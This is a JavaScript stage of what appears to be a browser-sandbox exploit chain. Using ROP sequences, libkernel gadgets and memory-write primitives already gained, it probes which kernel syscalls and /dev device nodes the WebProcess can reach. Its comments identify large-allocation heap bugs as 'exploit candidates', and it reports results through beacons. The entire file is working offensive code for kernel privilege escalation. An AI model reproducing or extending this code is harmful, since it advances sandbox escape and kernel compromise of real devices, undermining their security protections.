// Reachability sweep (SEQ model) — which large-kmem exploit candidates does the WebProcess sandbox reach?
//
// native_syscall/native_call are dead in poc_main (every call, even getpid, throws CAPTURE_RETRY_EXHAUSTED),
// so the sc_enum technique is out. The ROP-seq path (poc_run returns calls; results land at RESULT_OFF) IS
// live (devsweep.js proven). syscall_wrapper (libkernel close+7) returns libc -1 on error, so the seq gives
// the RETURN only, not errno:
//   DEVICE open: ret>=0 => OPENABLE (its d_ioctl surface is live) — a clean, decisive signal.
//   SYSCALL:     ret>=0 => reachable AND succeeded; ret<0 => error (ENOSYS-blocked vs EFAULT-reachable are
//                indistinguishable by return alone; flagged — a raw-gadget errno pass resolves those).
// getpid (auto slot 0) + socket are positive controls. Benign args; NON-DESTRUCTIVE, cannot panic.
//
// Beacons: RSWEEP / RS.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS_OPEN = 0x5, SYS_SOCKET = 0x61;
const O_RDWR_ = 2, O_NONBLOCK_ = 4;
const BAD = 0x0000414100000000; // invalid user ptr => EFAULT if deref'd

// [slot-id, name, args]
const SYSCALLS = [
  [SYS_SOCKET, 'socket(ctrl)', [2, 2, 0]],       // control: must succeed (ret=fd>=0)
  [573, 'sc573_weakmalloc', [0, 0, 0]],          // 80EC9E70->809B3860: malloc(v126+32)~4GiB + copyin (T_B)
  [622, 'sc622_ipmimgr', [0, 0, 0, 0, 0, 0]],    // <=1MiB content-controlled marshaller
  [629, 'sc629_physhm_open', [BAD, 0, 0, 0]],
  [630, 'sc630_physhm_unlink', [BAD]],
  [653, 'sc653_blockpool_new', [BAD]],           // 260KiB fixed kmem victim (one-shot alloc side effect)
  [657, 'sc657_blockpool_ctl', [BAD, 0, 0, 0]],
  [532, 'sc532_ctl', [BAD, 0, 0, 0, 0]],
];

const DEVS = [
  '/dev/null', '/dev/zero', '/dev/dce',          // controls (must open) + known-open
  '/dev/dmem', '/dev/gc', '/dev/sdma', '/dev/scanin', '/dev/ajm', '/dev/encdev',  // GPU/media (confirm reach)
  '/dev/lvd', '/dev/ctrlp', '/dev/dngl', '/dev/a53', '/dev/a53io', '/dev/pfsctldev',  // large-kmem ioctl leads
  '/dev/hmd_cmd', '/dev/dipsw', '/dev/bt', '/dev/usbctl', '/dev/sbl_srv', '/dev/notification0',
];

let sweep = null;

function poc_run() {
  const calls = [];
  // getpid is auto-prepended at slot 0 by the harness; our first call is at slot 1.
  for (const [num, , args] of SYSCALLS) calls.push(poc_syscall(num, args));
  const dev_first = calls.length + 1; // +1 for auto getpid slot 0
  for (const nm of DEVS) {
    const path = malloc(nm.length + 1);
    for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
    write8(path + nm.length, 0);
    calls.push(poc_syscall(SYS_OPEN, [path, O_RDWR_ | O_NONBLOCK_, 0]));
  }
  sweep = { sc_first: 1, sc_count: SYSCALLS.length, dev_first: dev_first, dev_count: DEVS.length };
  return calls;
}

function poc_main() {
  if (!sweep) { beacon('RSWEEP', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);

  beacon('RSWEEP', `getpid(ctrl slot0)=${slot(0)}  (>=0 means the seq executed)`);
  flush_beacons();

  beacon('RSWEEP', '--- syscalls (ret>=0 => reachable+ok; ret<0 => error/blocked, needs errno pass) ---');
  flush_beacons();
  for (let j = 0; j < sweep.sc_count; j++) {
    const ret = slot(sweep.sc_first + j);
    const tag = ret >= 0 ? ' <= REACHABLE+OK' : '';
    beacon('RS', `${SYSCALLS[j][0]} ${SYSCALLS[j][1]}: ret=${ret}${tag}`);
    flush_beacons();
  }

  beacon('RSWEEP', '--- /dev opens (ret>=0 => OPENABLE) ---');
  flush_beacons();
  const opened = [];
  for (let j = 0; j < sweep.dev_count; j++) {
    const ret = slot(sweep.dev_first + j);
    if (ret >= 0) opened.push(DEVS[j]);
    beacon('RS', `${DEVS[j]}: ret=${ret}${ret >= 0 ? ' <= OPEN' : ''}`);
    flush_beacons();
  }
  flush_beacons();
  beacon('RSWEEP', `done. opened=[${opened.join(' ')}]`);
  flush_beacons();
}
